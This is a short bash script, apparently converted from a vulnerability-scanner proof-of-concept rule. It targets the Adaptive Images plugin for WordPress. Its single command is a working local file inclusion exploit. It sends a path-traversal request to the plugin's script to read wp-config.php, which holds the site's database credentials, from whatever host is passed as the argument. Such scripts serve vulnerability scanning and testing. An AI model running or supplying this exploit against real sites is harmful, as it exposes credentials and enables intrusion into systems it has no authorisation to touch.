#!/bin/bash
# Converted from pocs\wordpress-ext-adaptive-images-lfi.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/wp-content/plugins/adaptive-images/adaptive-images-script.php?adaptive-images-settings[source_file]=../../../wp-config.php"
